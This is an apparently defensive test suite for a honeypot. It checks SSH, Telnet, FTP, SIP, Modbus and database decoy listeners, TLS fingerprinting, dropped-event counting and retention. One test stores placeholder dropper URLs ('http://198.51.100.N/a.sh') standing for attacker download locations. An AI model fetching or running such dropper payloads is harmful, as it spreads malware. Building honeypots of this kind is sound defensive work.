    async def asyncSetUp(self):
        linuxshell.SESSIONS.items.clear()
        self.knocks: list[Knock] = []
        self.fail_emit = False

        async def emit(knock):
            if self.fail_emit:
                raise RuntimeError("the store is gone")
            self.knocks.append(knock)

        self.port = free_port()
        self.pot = SshPot("127.0.0.1", self.port, os.path.join(tempfile.mkdtemp(), "host_key"),
                          "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10", emit, asyncio.get_running_loop(), 20, True)
        self.pot.auth_delay = lambda: 0
        self.pot.ledger = self.ledger = Ledger()
        self.pot.start()

    async def asyncTearDown(self):
        await asyncio.sleep(0.2)
        self.pot.stop()

    def client(self, **more) -> paramiko.SSHClient:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect("127.0.0.1", self.port, username="root", password="123456", look_for_keys=False,
                  allow_agent=False, timeout=10, banner_timeout=10, auth_timeout=10, **more)
        return c

    async def closed_row(self, wait=6.0) -> tuple[str, dict]:
        end = time.time() + wait
        while time.time() < end:
            for sid, row in self.ledger._sessions.items():
                if "end_reason" in row:
                    return sid, dict(row)
            await asyncio.sleep(0.05)
        self.fail("the session was never closed")

    async def test_an_exec_request(self):
        def run():
            c = self.client()
            try:
                _i, out, _e = c.exec_command("uname -a")
                return out.read()
            finally:
                c.close()

        out = await asyncio.to_thread(run)
        self.assertIn(b"Linux", out)
        sid, row = await self.closed_row()
        self.assertEqual((row["end_reason"], row["commands"], row["user"], row["password"], row["auth"]),
                         ("exec_done", 1, "root", "123456", "password"))
        self.assertIn("paramiko", row["client"])
        self.assertRegex(row["hassh"], r"^[0-9a-f]{32}$")
        self.assertEqual(row["extra"]["request"], "exec")
        self.assertIn("curve25519", row["extra"]["hassh_algorithms"])
        await asyncio.sleep(0.2)
        login, cmd = self.knocks
        self.assertEqual((login.sid, cmd.sid), (sid, sid))
        self.assertEqual((login.detail["seq"], cmd.detail["seq"]), (1, 2))
        self.assertEqual(cmd.detail["request"], "exec")
        self.assertIn(";", login.detail["hassh_algorithms"])
        self.assertEqual(hashlib.md5(login.detail["hassh_algorithms"].encode()).hexdigest(), login.hassh)
        self.assertNotIn("123456", json.dumps(cmd.detail))

    async def test_a_typed_shell_with_a_terminal_and_an_environment(self):
        def run():
            c = self.client()
            try:
                chan = c.get_transport().open_session()
                chan.get_pty("xterm-256color", 132, 43)
                try:
                    chan.set_environment_variable("LANG", "C.UTF-8")
                    chan.set_environment_variable("SECRET_TOKEN", "v" * 500)
                except paramiko.SSHException:
                    pass                                   # refused, as a stock sshd refuses it
                chan.invoke_shell()
                time.sleep(0.5)
                for ch in "whoami":
                    chan.send(ch)
                    time.sleep(0.05)
                chan.send("\r")
                time.sleep(0.5)
                chan.send("uname -a\r")
                time.sleep(0.5)
                chan.send("\x04")
                time.sleep(0.5)
            finally:
                c.close()

        await asyncio.to_thread(run)
        _sid, row = await self.closed_row()
        self.assertEqual((row["end_reason"], row["commands"]), ("ctrl_d", 2))
        self.assertEqual((row["term"], row["cols"], row["rows"]), ("xterm-256color", 132, 43))
        self.assertEqual(row["extra"]["request"], "shell")
        self.assertEqual(row["extra"]["env"], [["LANG", "C.UTF-8"], ["SECRET_TOKEN", "v" * 200]])
        self.assertGreater(row["bytes_in"], 10)
        self.assertGreater(row["bytes_out"], 50)
        await asyncio.sleep(0.2)
        typed, pasted = [k.detail["shell"][0] for k in self.knocks if k.detail.get("shell")]
        self.assertEqual((typed["cmd"], typed["typing"]["paste"], typed["typing"]["keys"]), ("whoami", False, 6))
        self.assertGreaterEqual(typed["typing"]["ms_total"], 200)
        self.assertEqual((pasted["cmd"], pasted["typing"]["paste"]), ("uname -a", True))
        self.assertEqual(self.knocks[-1].detail["request"], "shell")

    async def test_sftp_is_refused_and_recorded(self):
        def run():
            c = self.client()
            try:
                with self.assertRaises(paramiko.SSHException):
                    c.open_sftp()
            finally:
                c.close()

        await asyncio.to_thread(run)
        _sid, row = await self.closed_row()
        self.assertEqual(row["end_reason"], "subsystem_refused")
        await asyncio.sleep(0.2)
        k = self.knocks[-1]
        self.assertEqual(k.lines, [("subsystem", "sftp"), ("answer", "refused, no file transfer is offered")])
        self.assertEqual((k.detail["subsystem"], k.detail["refused"]), ("sftp", True))

    async def test_every_public_key_offered_is_kept(self):
        key = paramiko.RSAKey.generate(2048)

        def run():
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                c.connect("127.0.0.1", self.port, username="root", pkey=key, look_for_keys=False, allow_agent=False,
                          timeout=10, banner_timeout=10, auth_timeout=10)
            except paramiko.SSHException:
                pass
            finally:
                c.close()

        await asyncio.to_thread(run)
        await asyncio.sleep(0.3)
        offered = [k for k in self.knocks if k.detail.get("pubkey")]
        self.assertTrue(offered)
        pub = offered[0].detail["pubkey"]
        self.assertEqual((pub["type"], pub["bits"], pub["key"]), ("ssh-rsa", 2048, key.get_base64()))
        want = hashlib.sha256(key.asbytes()).digest()
        import base64
        self.assertEqual(pub["sha256"], "SHA256:" + base64.b64encode(want).decode().rstrip("="))
        self.assertTrue(offered[0].password.startswith("<ssh-rsa "))       # the old short form is still the "password"

    async def test_an_event_that_cannot_be_recorded_is_logged_and_counted(self):
        self.fail_emit = True
        with self.assertLogs("uninvited.ssh", logging.WARNING) as logs:
            def run():
                c = self.client()
                try:
                    c.exec_command("id")[1].read()
                finally:
                    c.close()

            await asyncio.to_thread(run)
            await asyncio.sleep(0.4)
        self.assertTrue(any("not recorded" in line and "the store is gone" in line for line in logs.output))
        tallies = self.ledger.drain()[0]
        self.assertEqual(tallies[("drop", "SSH", "emit_failed")], 2)        # the login and the command
        store = temp_store()
        try:
            again = Ledger()
            again.drop("emit_failed", "SSH", 2)
            store.flush(again)
            self.assertEqual(store.health()["drop"]["last"]["by_key"], {"emit_failed": 2})
        finally:
            store.close()

    def test_an_event_for_a_loop_that_is_gone_is_counted(self):
        loop = asyncio.new_event_loop()
        loop.close()

        async def emit(knock):
            return None

        pot = SshPot.__new__(SshPot)
        pot.emit, pot.loop, pot.ledger = emit, loop, Ledger()
        with self.assertLogs("uninvited.ssh", logging.WARNING):
            pot._send(Knock(proto="SSH", ip=IP, port=22))
        self.assertEqual(pot.ledger.drain()[0], {("drop", "SSH", "emit_not_queued"): 1})


class DropTests(unittest.IsolatedAsyncioTestCase):
    async def test_a_listener_counts_an_event_it_could_not_record(self):
        async def emit(knock):
            raise RuntimeError("the store is gone")

        ledger = Ledger()
        listener = listeners.TelnetListener({"port": 0}, emit, asyncio.Semaphore(10))
        listener.ledger = ledger
        with self.assertRaises(RuntimeError):
            await listener.emit(listener.knock(IP, 23))
        self.assertEqual(ledger.drain()[0], {("drop", "TNET", "emit_failed"): 1})

    async def test_a_connection_over_the_limit_is_counted(self):
        emit, ledger = Collector(), Ledger()
        limiter = asyncio.Semaphore(1)
        listener = listeners.FtpListener({"port": 0}, emit, limiter)
        listener.ledger = ledger
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            await limiter.acquire()
            _r, writer = await asyncio.open_connection("127.0.0.1", port)
            await asyncio.sleep(0.2)
            writer.close()
        finally:
            limiter.release()
            server.close()
        self.assertEqual(ledger.drain()[0], {("drop", "FTP", "max_connections"): 1})
        self.assertEqual(emit.knocks, [])

    async def test_sip_datagrams_over_the_rate_limit_are_counted(self):
        for cls in (listeners.SipUdpProtocol, potlisteners.SipPotUdpProtocol):
            emit = Collector()
            proto = cls(emit, 5060, listeners.UdpGuard(per_source=2))
            proto.ledger = Ledger()
            packet = b"OPTIONS sip:100@203.0.113.1 SIP/2.0\r\nVia: SIP/2.0/UDP 198.51.100.3\r\n\r\n"
            for _ in range(5):
                proto.datagram_received(packet, ("198.51.100.3", 5060))
            await asyncio.sleep(0.1)
            self.assertEqual(len(emit.knocks), 2, cls.__name__)
            self.assertEqual(proto.ledger.drain()[0], {("drop", "SIP", "sip_udp_rate"): 3}, cls.__name__)

    async def test_a_sip_recording_that_fails_is_counted(self):
        async def emit(knock):
            raise RuntimeError("no")

        proto = listeners.SipUdpProtocol(emit, 5060)
        proto.ledger = Ledger()
        with self.assertLogs("uninvited.listen", logging.WARNING):
            proto.datagram_received(b"OPTIONS sip:1@203.0.113.1 SIP/2.0\r\n\r\n", ("198.51.100.3", 5060))
            await asyncio.sleep(0.1)
        self.assertEqual(proto.ledger.drain()[0], {("drop", "SIP", "emit_failed"): 1})

    async def test_industrial_reads_past_the_cap_are_counted(self):
        emit, ledger = Collector(), Ledger()
        listener = listeners.ModbusListener({"port": 0}, emit, asyncio.Semaphore(10))
        listener.ledger = ledger
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            for tid in range(12):
                writer.write(struct.pack(">HHHB", tid, 0, 6, 1) + bytes([3, 0, 0, 0, 2]))     # read holding registers
                await asyncio.wait_for(reader.read(256), 5)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            server.close()
        self.assertEqual(len(emit.knocks), listener.MAX_READS_LOGGED)
        self.assertEqual(ledger.drain()[0], {("drop", "MODBUS", "ics_read_cap"): 12 - listener.MAX_READS_LOGGED})

    def test_the_store_counts_what_it_cuts(self):
        from uninvited import droppers
        store = temp_store()
        try:
            k = Knock(proto="HTTP", ip=IP, port=80, username="u" * 600, raw=b"G" * 5000, raw_sig=b"sig",
                      detail={"method": "GET"})
            k.droppers = [droppers.Dropper(f"http://198.51.100.{i}/a.sh", f"198.51.100.{i}", 80, "http", "a.sh", None)
                          for i in range(1, 8)]
            over = len(k.droppers) - 5
            self.assertGreater(over, 0)
            store.record(k)
            store.record(shell_knock("cat big", out="z" * 601))
            keys = store.health()["drop"]["total"]["by_key"]
            self.assertEqual(keys, {"droppers_over_cap": over, "field_truncated": 1, "payload_truncated": 1,
                                    "shell_output_truncated": 1})
            self.assertEqual(store.health()["drop"]["total"]["by_proto"], {"HTTP": over + 2, "TNET": 1})
        finally:
            store.close()

    def test_a_ledger_is_bounded_and_thread_safe(self):
        ledger = Ledger()
        threads = [threading.Thread(target=lambda: [ledger.drop("x", "SSH") for _ in range(500)]) for _ in range(8)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        self.assertEqual(ledger.drain()[0], {("drop", "SSH", "x"): 4000})
        for i in range(Ledger.MAX_SESSIONS + 10):
            ledger.session(f"{i:016x}", proto="TNET")
        tallies, sessions, _arts = ledger.drain()
        self.assertEqual(len(sessions), Ledger.MAX_SESSIONS)
        self.assertEqual(tallies, {("drop", "ALL", "ledger_full"): 10})
        self.assertFalse(ledger.pending)


class RawBytesTests(unittest.IsolatedAsyncioTestCase):
    async def test_the_database_decoys_keep_their_first_bytes_once_per_signature(self):
        store = temp_store()
        try:
            rec = {"username": None, "password": None, "lines": [("command", "INFO")], "detail": {"command": "INFO"},
                   "droppers": []}
            for cls in (listeners.RedisListener, listeners.MongoListener):
                emit = Collector()
                listener = cls({"port": 0}, emit, asyncio.Semaphore(10))
                raw = b"*1\r\n$4\r\nINFO\r\n" + b"x" * 5000
                await listener._emit_record(dict(rec, detail={"command": "INFO"}), IP, 4000, raw)
                await listener._emit_record(dict(rec, detail={"command": "INFO"}), IP, 4000, raw)
                await listener._emit_record(dict(rec, detail={"command": "INFO"}), IP, 4000, b"")
                first, second, empty = emit.knocks
                self.assertEqual(len(first.raw), 4096)
                self.assertTrue(first.raw_sig.startswith(cls.proto.encode()))
                self.assertIsNone(empty.raw_sig)
                store.record(first)
                store.record(second)
                row = store._one("SELECT count, LENGTH(raw) AS n FROM payloads WHERE proto = ?", (cls.proto,))
                self.assertEqual((row["count"], row["n"]), (2, 4096))
                self.assertEqual(first.detail["payload"], second.detail["payload"])
        finally:
            store.close()

    def test_the_sql_decoys_pass_a_signature_too(self):
        src = (ROOT / "uninvited" / "listeners.py").read_text(encoding="utf-8")
        block = src[src.index("class _SqlListener"):src.index("class MysqlListener")]
        self.assertIn("knock.raw_sig = payload.signature(self.proto", block)
        self.assertIn("payload.MAX_RAW", block)


def client_hello(sni: bytes = b"example.org", alpn: bytes = b"h2", grease: bool = True) -> bytes:
    """A TLS 1.3 ClientHello in one record, built by hand."""
    def ext(kind: int, data: bytes) -> bytes:
        return struct.pack(">HH", kind, len(data)) + data

    ciphers = ([0x0A0A] if grease else []) + [0x1301, 0x1302, 0xC02F]
    exts = b""
    if grease:
        exts += ext(0x1A1A, b"")
    exts += ext(0x0000, struct.pack(">HBH", len(sni) + 3, 0, len(sni)) + sni)
    exts += ext(0x000A, struct.pack(">HHH", 4, 0x001D, 0x0017))
    exts += ext(0x000B, b"\x01\x00")
    exts += ext(0x000D, struct.pack(">HHH", 4, 0x0403, 0x0804))
    exts += ext(0x0010, struct.pack(">HB", len(alpn) + 1, len(alpn)) + alpn)
    exts += ext(0x002B, b"\x04" + struct.pack(">HH", 0x0304, 0x0303))
    body = (struct.pack(">H", 0x0303) + b"\x11" * 32 + b"\x00"
            + struct.pack(">H", 2 * len(ciphers)) + b"".join(struct.pack(">H", c) for c in ciphers)
            + b"\x01\x00" + struct.pack(">H", len(exts)) + exts)
    shake = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + struct.pack(">H", len(shake)) + shake


class TlsFingerprintTests(unittest.IsolatedAsyncioTestCase):
    def test_ja4_from_the_parsed_hello(self):
        record = client_hello()
        hello = tlsfp.parse_client_hello(record)
        self.assertEqual(listeners._signature_algorithms(record), [0x0403, 0x0804])
        got = listeners.ja4(hello, record)
        want_b = hashlib.sha256(b"1301,1302,c02f").hexdigest()[:12]
        want_c = hashlib.sha256(b"000a,000b,000d,002b_0403,0804").hexdigest()[:12]
        self.assertEqual(got, f"t13d0306h2_{want_b}_{want_c}")
        self.assertEqual(listeners.ja4(tlsfp.parse_client_hello(client_hello(grease=False)), client_hello(grease=False)), got)
        self.assertEqual(listeners._signature_algorithms(b"\x16\x03\x01\x00"), [])
        self.assertEqual(listeners._signature_algorithms(record[:60]), [])

    async def test_a_hello_on_a_web_port_carries_ja3_and_ja4(self):
        emit = Collector()
        listener = listeners.HttpListener({"port": 0}, emit, asyncio.Semaphore(10))
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            _r, writer = await asyncio.open_connection("127.0.0.1", port)
            writer.write(client_hello())
            await writer.drain()
            await asyncio.sleep(0.4)
            writer.close()
        finally:
            server.close()
        k = emit.knocks[0]
        self.assertEqual(k.ja3, k.detail["ja3"])
        self.assertEqual(hashlib.md5(k.detail["ja3_text"].encode()).hexdigest(), k.ja3)
        self.assertRegex(k.detail["ja4"], r"^t13d0306h2_[0-9a-f]{12}_[0-9a-f]{12}$")
        self.assertIsNone(k.sid)                               # a web request has no session
        self.assertNotIn("sid", k.detail)


class RetentionTests(unittest.TestCase):
    def test_prune_takes_old_sessions_repeats_files_and_hours(self):
        store = temp_store()
        try:
            old = time.time() - 200 * 86400
            store.session_write("dddddddddddddddd", proto="TNET", ip=IP, port=23, start_ts=old)
            store.session_write("eeeeeeeeeeeeeeee", proto="TNET", ip=IP, port=23, start_ts=time.time())
            k = shell_knock("start")
            k.ts = int(old)
            store.collapse(k, "repeat")
            store.collapse(shell_knock("start2"), "repeat")
            store.keep_artifact({"sha256": SHA_A, "data": b"A"}, IP, "TNET", ts=old)
            store.prune(90)
            self.assertIsNone(store.session("dddddddddddddddd"))
            self.assertIsNotNone(store.session("eeeeeeeeeeeeeeee"))
            self.assertEqual([r["cmd"] for r in store.cmd_repeats()], ["start2"])
            self.assertIsNone(store.artifact(SHA_A))
            self.assertEqual(store._one("SELECT COUNT(*) AS n FROM tallies WHERE hour < ?",
                                        (int(time.time()) - 100 * 86400,))["n"], 0)
            self.assertEqual(store.health()["collapsed"]["total"]["count"], 2)       # the running total stays
        finally:
            store.close()


if __name__ == "__main__":
    unittest.main()
